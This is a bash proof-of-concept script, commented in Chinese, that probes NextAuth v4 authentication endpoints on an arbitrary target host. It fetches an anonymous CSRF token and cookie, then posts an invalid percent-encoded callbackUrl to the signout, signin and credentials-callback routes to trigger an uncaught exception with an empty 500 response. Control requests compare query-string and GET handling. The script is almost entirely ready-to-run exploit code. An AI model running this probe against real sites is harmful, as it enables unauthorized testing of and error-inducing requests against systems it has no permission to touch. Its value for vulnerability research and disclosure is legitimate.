#!/usr/bin/env bash
# NextAuth v4: POST body 非法 callbackUrl -> 未捕获异常 -> 空体 500
# 用法: TARGET=https://host bash nextauth_v4_post_body_callbackurl_500.sh
# 仅做两次请求的可用性验证，不写任何数据。
set -u
TARGET="${TARGET:?set TARGET=https://host}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
JAR="$(mktemp)"
trap 'rm -f "$JAR"' EXIT

# ---------- 1) 匿名取 CSRF token + 配对 cookie ----------
CSRF_JSON=$(curl -sS --path-as-is -A "$UA" -c "$JAR" "$TARGET/api/auth/csrf")
TOKEN=$(printf '%s' "$CSRF_JSON" | sed -n 's/.*"csrfToken":"\([^"]*\)".*/\1/p')
echo "[1] csrf: $CSRF_JSON"
echo "[1] token: $TOKEN"
echo "[1] cookie: $(grep -i csrf "$JAR" | awk '{print $6"="$7}')"
[ -z "$TOKEN" ] && { echo "[-] 拿不到 csrfToken：目标可能不是 NextAuth v4，或 /api/auth/csrf 被拦"; exit 1; }

probe() {  # $1=path  $2=callbackUrl  $3=mode(body|query)  $4=ctype
  local path="$1" cb="$2" mode="$3" ctype="${4:-application/x-www-form-urlencoded}"
  if [ "$mode" = query ]; then
    curl -sS --path-as-is -A "$UA" -b "$JAR" -o /dev/null \
      -w '%-42s -> %{http_code} %{size_download}B\n' \
      -X POST "$TARGET$path?callbackUrl=$cb" -H "Content-Type: $ctype" \
      --data "csrfToken=$TOKEN&json=true"
  else
    curl -sS --path-as-is -A "$UA" -b "$JAR" -o /dev/null \
      -w '%-42s -> %{http_code} %{size_download}B\n' \
      -X POST "$TARGET$path" -H "Content-Type: $ctype" \
      --data "csrfToken=$TOKEN&json=true&callbackUrl=$cb"
  fi
}

echo "[2] body 承载 %zz（缺陷成立判据：500 + 0B）"
probe /api/auth/signout            '%zz' body
probe /api/auth/callback/credentials '%zz' body
probe /api/auth/signin/credentials   '%zz' body

echo "[3] 对照组：合法相对 callbackUrl（应 200 + JSON url）"
probe /api/auth/signout '%2Fdashboard' body

echo "[4] 对照：同一非法值走 query（应 500 + 107B JSON Configuration 错误）"
probe /api/auth/signout '%zz' query

echo "[5] 对照：同一非法值走 GET（应 302 -> /login?error=Configuration）"
curl -sS --path-as-is -A "$UA" -o /dev/null -D - "$TARGET/api/auth/signout?callbackUrl=%zz" | head -5

# 手工等效：
#   curl -sS -c jar.txt "$TARGET/api/auth/csrf"
#   curl -sS -b jar.txt -o /dev/null -w '%{http_code} %{size_download}\n' \
#     -X POST "$TARGET/api/auth/signout" \
#     -H 'Content-Type: application/x-www-form-urlencoded' \
#     --data-urlencode "csrfToken=$TOKEN" --data 'json=true' --data 'callbackUrl=%zz'
